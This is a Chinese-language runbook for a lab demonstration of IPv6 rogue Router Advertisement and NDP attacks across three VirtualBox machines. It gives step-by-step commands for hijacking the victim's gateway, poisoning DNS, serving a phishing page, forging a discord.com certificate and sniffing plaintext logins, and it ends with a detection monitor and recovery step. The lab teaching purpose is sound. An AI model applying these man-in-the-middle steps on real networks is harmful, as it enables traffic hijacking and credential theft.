# Demo Runbook — IPv6 RA/NDP 攻擊展示

報告當天照這份跑。參數都在 `configs/lab.conf`,所以指令很短。
角色:**R**(合法路由器)、**A**(攻擊者)、**V**(受害者,Desktop 純 IPv6)。
位址速查:R=`2001:db8:1::1`(MAC `08:00:27:40:7d:4a`)、A=`2001:db8:1:0:a00:27ff:feef:2ffc`。

---

## 開錄前(一次性準備)

**R**
```bash
sudo systemctl status radvd --no-pager     # active (running)
sudo sysctl -w net.ipv6.conf.all.forwarding=1
```
**A**(混雜模式在 VBox 設為 Deny;開轉送並擋 Redirect,MITM 才穩定)
```bash
systemctl status dnsmasq --no-pager        # active (running),已載入 configs/dnsmasq-evil.conf
openssl req -x509 -newkey rsa:2048 -nodes -keyout key.pem -out cert.pem -days 1 -subj "/CN=discord.com"
sudo sysctl -w net.ipv6.conf.all.forwarding=1
sudo ip6tables -A OUTPUT -p icmpv6 --icmpv6-type redirect -j DROP
```
**V(Desktop,設成純 IPv6)**
```bash
sudo nmcli con mod "netplan-enp0s3" ipv4.method disabled ipv4.dns "" ipv4.addresses "" ipv4.gateway "" ipv6.method auto
sudo nmcli con up "netplan-enp0s3"
```
> 要還原 IPv4:`sudo nmcli con mod "netplan-enp0s3" ipv4.method auto && sudo nmcli con up "netplan-enp0s3"`(labnet 無 DHCP 時仍取不到,真要 IPv4 外網需在 VBox 接回 NAT 卡)

---

## 展示弧線

1. **基準** — V:`ip -6 route` → 預設閘道是 R
2. **搶閘道** — A:`sudo python3 src/rogue_ra.py`(讀 lab.conf,含 RDNSS)
   V:`ip -6 route` → 閘道變成攻擊者的 link-local(例:`fe80::a00:27ff:feef:2ffc`,metric 512 pref high)
3. **MITM** — A:`sudo tcpdump -i enp0s8 -n icmp6`
   V:`ping6 -c3 2001:4860:4860::8888` → 封包出現在 A
4. **DNS 劫持** — V:`resolvectl query discord.com` → 回攻擊者位址
5. **攔截 B(讀明文)** — 見下節
6. **釣魚(HTTP)** — A:`sudo python3 src/evil_web.py --port 80`
   V 瀏覽器:`http://zero.webappsecurity.com` → 落到假頁、網址列是真域名、無鎖頭無警告
7. **HTTPS 擋下** — A:`sudo python3 src/evil_web.py --port 443 --tls cert.pem key.pem`
   V 瀏覽器:`https://discord.com` → 憑證警告(連不進去)
8. **防禦** — V(或任一台):`sudo python3 src/ra_monitor.py` → 當場告警
9. **恢復** — A:在 rogue_ra 視窗按 Ctrl-C → 撤回 RA,V 閘道退回 R

---

## 攔截 B:victim 連真站、攻擊者讀明文

**R(架真站,放一個 off-link 位址)**
```bash
sudo ip -6 addr add 2001:db8:2::1/64 dev enp0s8
sudo python3 src/legit_site.py --port 80
```
**A(前面開錄前已開轉送、擋 Redirect;這裡加往 R 的路由 + 抓包)**
```bash
sudo ip -6 route add 2001:db8:2::/64 via fe80::a00:27ff:fe40:7d4a dev enp0s8
sudo tcpdump -i enp0s8 -A -n 'tcp port 80 and host 2001:db8:2::1'
```
**V 瀏覽器**:開 `http://[2001:db8:2::1]/`,輸入帳密登入
→ A 的 tcpdump 顯示明文 `user=...&pass=...`(victim 連的是真站,帳密在途中被讀走)

---

## 用 Wireshark 看封包(比純文字專業)

`tcpdump` 是命令列的封包擷取工具;Wireshark 是同一件事的 GUI 版,還能「Follow HTTP Stream」把明文整段攤開。攻擊者是無桌面的 Server,但封包要在**攻擊者**(中間人)這裡抓,兩個做法:

**做法一(推薦,現場即時):Wireshark 遠端擷取(sshdump)**
宿主(Windows,已裝 Wireshark)→ 擷取 → 介面清單找 **SSH remote capture: sshdump** → 齒輪設定:
- Server `127.0.0.1`、Port `2223`(攻擊者的 SSH 轉發埠)、帳號 `user`、金鑰或密碼
- Remote capture command 填 `sudo tcpdump -i enp0s8 -U -w -`(已設免密碼 sudo)
- Remote interface 留空(用上面的 command)
→ 封包即時串流進宿主的 Wireshark GUI,在中間人這台看,畫面最專業。

**做法二(簡單,事後開):tcpdump 存檔 → Wireshark 開**
```bash
# A:
sudo tcpdump -i enp0s8 -w /tmp/mitm.pcap 'tcp port 80 or icmp6'
# 停止後從宿主拉回來,用 Wireshark 開:
# (宿主) scp attacker:/tmp/mitm.pcap .
```
在 Wireshark 對 HTTP 封包按右鍵 → Follow → HTTP Stream,就能看到 `user=...&pass=...` 整段明文。

**做法三(留在終端機):tshark**
`tshark` 是 Wireshark 的 CLI 版、同一套解析器:`sudo tshark -i enp0s8 -Y http`
